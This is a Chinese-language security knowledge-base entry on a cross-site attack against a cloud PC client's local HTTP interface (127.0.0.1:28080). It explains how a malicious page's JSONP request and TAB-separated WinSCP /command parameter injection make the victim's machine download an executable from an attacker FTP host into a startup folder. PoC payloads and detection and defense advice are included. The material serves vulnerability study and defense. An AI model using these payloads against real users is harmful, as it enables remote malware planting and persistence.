---
id: web-generic-csrf-cloud-pc-client-localhost-jsonp-winscp-command-injection
title: 某云 PC 客户端本地 HTTP 接口（127.0.0.1:28080）JSONP 跨站调用：恶意网页用 GET /connector/json?data=base64(JSON) 驱动客户端调用 WinSCP，经参数注入 /command 下载木马到本地
type: scenario
domain: web
path: web/generic/csrf
technique: pc-client-localhost-jsonp-csrf-winscp-command-injection
tags:
- csrf
- localhost
- pc-client
- jsonp
- command-injection
- parameter-injection
- winscp
- file-download
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1536
  verified_at: '2026-12-22T15:03:28+08:00'
  notes: 已对照原文核对；28080 端口、/connector/json 的 data(base64 JSON) 与 jsoncallback、Runtime.exec 无 shell 判定、TAB 绕引号与 /command 下载流程均与原文一致；厂商/域名/账号/密码哈希已匿名化为占位符；无图可读，仅依据正文核对
url: /docs/web/generic/csrf/web-generic-csrf-cloud-pc-client-localhost-jsonp-winscp-command-injection/
draft: false
kb_aliases:
- PC 客户端 本地接口 跨站调用
- 127.0.0.1 本地 HTTP 接口 CSRF
- connector/json data base64 JSONP
- 云客户端 命令执行 挖掘
- 本地客户端 GET CSRF
- WinSCP 参数注入 下载文件
- jsoncallback 本地接口
---

## 一句话结论

某云服务器 PC 客户端在本地 `127.0.0.1:28080` 起了一个 Jetty 服务，Web 控制台通过 `GET /connector/json?data=<base64 JSON>&jsoncallback=...` 与它通信，`data` 里 `type:scp` 的字段被拼成 `WinSCP.exe ...` 命令行；该接口不校验请求来源，任意网页可用 JSONP/script 标签跨站发出同样的 GET 请求，把 `username` 等字段换成含 WinSCP 开关的参数注入 payload（用 TAB 分隔绕过引号包裹），经 WinSCP `/command` 脚本模式从攻击者 FTP 把任意文件下载到本地指定路径（如启动目录）实现持久化。

## 原理

- **本地 HTTP 接口**：客户端安装目录下有 `rest-server` 监听固定端口 28080；在 Web 主机管理页点"文件传输"时，浏览器向 `http://127.0.0.1:28080` 发 GET 请求（`/connector/json?data=<base64>&jsoncallback=jQuery...`），客户端用 Jetty 处理并调用 `WinSCP.exe` 连接目标主机。
- **接口可被任意网页跨站调用**：接口是 JSONP（带 `jsoncallback` 参数），用 GET + base64 JSON 传参，没有 token/来源校验；攻击者做一个 HTML 页面，用 `<script src="http://127.0.0.1:28080/connector/json?data=...">` 之类请求即可让受害者浏览器向本机客户端发指令（原文称"利用原理类似 get 型 csrf"）。
- **data 内容**：base64 解码后是 `{'type':'scp','username':...,'password':...,'server':...,'port':...,'width':...,'height':...}`；客户端把 username/password/server/port 拼成 `WinSCP.exe <username>@<password>@<server>:<port>` 形式的命令行（error.log 可见 `WinSCP.exe <user>@<host>@<port>#<id>:MD5#<hash>@<server>:<port>`）。
- **Java Runtime.exec 不能直接命令注入**：`username` 注入 `ipconfig>c:\ff&&xxoo...` 在日志里拼出的命令行"语法上成立"，但 C 盘没有生成文件——Java `Runtime.exec`/`ProcessBuilder` 把字符串按空白切成 argv 交给 `execve`，不经过 shell，`&&`、`>`、`|` 只是普通参数。
- **引号包裹与 TAB 绕过**：注入带空格的参数（如 `/a -b ...`）时，客户端会给该参数加双引号，使其变成单个 argv，WinSCP 开关失效；反复 fuzz 发现用 TAB 代替空格，程序不会加双引号 → 注入的 `/command`、`/log=` 等成为独立开关。
- **WinSCP /command 脚本**：WinSCP 支持 `/command "..." "..."` 执行脚本命令：`"option confirm off" "open ftp://anonymous:anonymous@<attacker>" "get 1.exe C:\path\1.exe" "exit" /log=scp4.log`；`/log=` 可把 WinSCP 日志写到指定文件便于调试。SCP 方式需要 `-hostkey="ssh-rsa 2048 <fingerprint>"`，hostkey 会因机器/重启变化而失效；FTP 是明文协议、无 hostkey 校验，最稳。
- **为什么成立**：本地接口把"浏览器来的参数"直接当命令行参数传给 WinSCP，而 WinSCP 自身有 `/command` 脚本执行能力（可 open 任意协议、get/put 任意文件）；跨站可达 + 参数注入 + 程序自身功能 = 任意文件下载。

## 触发条件

- 目标机器安装并运行该云 PC 客户端（本地 `127.0.0.1:28080` 监听）。
- 攻击者能诱导受害者访问其网页（钓鱼链接、论坛/IM 中插入的图片或链接等）。
- 客户端版本对 `/connector/json` 接口无来源校验/无 token（原文 2016 年测试时如此）。
- 客户端调用 WinSCP 且参数可注入（TAB 分隔可绕开引号包裹）。
- 攻击者有一个可被访问的 FTP 服务器托管恶意文件（或 SCP 服务器但需处理 hostkey）。

## 利用步骤

1. 安装客户端，在 Web 主机管理页点"文件传输"，抓包看到浏览器向 `127.0.0.1:28080` 发 `GET /connector/json?data=<base64>&jsoncallback=...`，base64 解码 data 得到 JSON（type/username/password/server/port/width/height）。
2. 确认 `username` 可引入脏数据：改成 `"|xxoo...` 后 base64 再发，error.log 显示参数已传入。
3. 确认无法直接命令注入：`ipconfig>c:\ff&&xxoo...` 在 error.log 中命令行语法成立但无文件生成（Runtime.exec 不走 shell）。
4. 参数注入：`username` 用 TAB 分隔的 `/command ... /log=...` 注入 WinSCP 开关（空格会被双引号包裹导致失效）。
5. 构造 WinSCP 脚本：`/command<TAB>"open<TAB>ftp://anonymous:anonymous@<attacker-domain>"<TAB>"get<TAB>1.exe<TAB>C:\path\1.exe"<TAB>"exit"<TAB>/log=scp4.log`；先 SCP（需 `-hostkey` 且会变）后改 FTP。
6. 把 base64 后的 data 放进恶意 HTML 的请求（如 `<script src=...>`），托管到 Web 服务器；受害者访问后 WinSCP 后台下载文件到 `C:\path\1.exe`，FTP 与 WinSCP 日志可确认成功。
7. 实际利用：把文件下载到开机启动目录或覆盖其它 exe，实现开机自启/执行。

## PoC

```text
# 原始请求（Web 控制台 → 本地客户端）
GET /connector/json?data=eyd0eXBlJzonc2NwJ...&jsoncallback=jQuery1112...&*=1464068504558 HTTP/1.1
Host: 127.0.0.1:28080
Referer: http://<cloud-host>/server

# data 解码后
{'type':'scp','username':'...','password':'...','server':'...','port':'22222','width':'1366','height':'768'}
```

```text
# 参数注入 payload（空格用 TAB 代替；username 字段）
/command<TAB>"open<TAB>ftp://anonymous:anonymous@<attacker-domain>"<TAB>"get<TAB>1.exe<TAB>C:\path\1.exe"<TAB>"exit"<TAB>/log=scp4.log<TAB>xxoo...

# 恶意网页（示意）：诱导浏览器向本地客户端发 JSONP GET
<script src="http://127.0.0.1:28080/connector/json?data=<base64(payload)>&jsoncallback=cb"></script>
```

## 变体与关联

- 变体：SCP 方式需 `-hostkey="ssh-rsa 2048 <指纹>"`，hostkey 随机器/重启变化，不如 FTP 稳定。
- 变体：目标文件放到开机启动目录或覆盖其它 exe → 自启动。
- 关联：[[web-java-rce-runtime-exec-string-prefix-program-command-injection]]（Runtime.exec 无 shell 的前缀可控注入）、[[web-generic-command-injection-api-shell-semantics]]（shell/非 shell 判定）、[[web-generic-csrf-uebersicht-localhost-run-shell-command-text-plain-form]]（本地 HTTP 服务被网页跨站调用执行命令的另一例）、[[web-java-rce-tab-bypass-quote-winscp-command-switch-injection]]（TAB 绕引号 + WinSCP /command 细节）。
- 边界：客户端若对接口加 token/来源校验（Origin/Referer）、或对参数做转义/不经 WinSCP 则失效；依赖受害者本机运行该客户端并访问恶意页面。

## 检测与防御

- 防御：本地 HTTP 接口加随机 token（由 Web 控制台页面注入并校验）与来源校验（Origin/Referer、Host 白名单），不要用 JSONP；对传给 WinSCP 的参数做严格白名单/转义，不要用字符串拼接命令行。
- 检测：本地 28080 端口出现带 `jsoncallback` 的异常 `data`（含 `/command`、TAB、`open` 等）；WinSCP 日志中出现异常 `open ftp://`/`get`；客户端 error.log 中 exec 参数异常；非预期写入启动目录的可执行文件。
- 加固：客户端与服务端接口加签名校验；限制 WinSCP 仅用于预期的文件传输。
